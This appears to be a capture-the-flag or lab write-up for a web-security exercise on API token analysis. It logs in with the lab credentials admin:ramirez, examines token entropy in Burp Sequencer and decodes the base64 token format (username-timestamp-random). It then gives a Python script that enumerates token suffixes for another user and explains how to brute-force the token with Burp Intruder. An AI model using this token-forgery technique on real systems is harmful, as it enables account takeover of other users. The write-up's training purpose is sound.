Done on api-token-analysis

- Explore the application
- Login via admin:ramirez
- you can view the token in response in burp

### Attacking
- send request to sequencer
- configure token location
- start live capture
- you will understand the entropy of the token how it can change


To understand the token
- it is base64 token can decode via online or command as well
- echo -n 'token' | base64 -d
- It is username-timestamp-{{randomstring}}

- try logging to jeremy user of the account


Answer:
- create list of tokens from python script
- input list to payload and in payload processing select encode and base64 and startattack
- based on content length you can find out the right token

```
chars = 'abcdefghijklmnopqrstuvwxyz'
prefix = 'jeremy-15:29:08-'
perms =[]

for i in range(len(chars)):
	for j in range(len(chars)):
		for k in range(len(chars)):
			perms.append(prefix + chars[i] + chars[j] + chars[k])

for perm in perms:
	print(perm)
```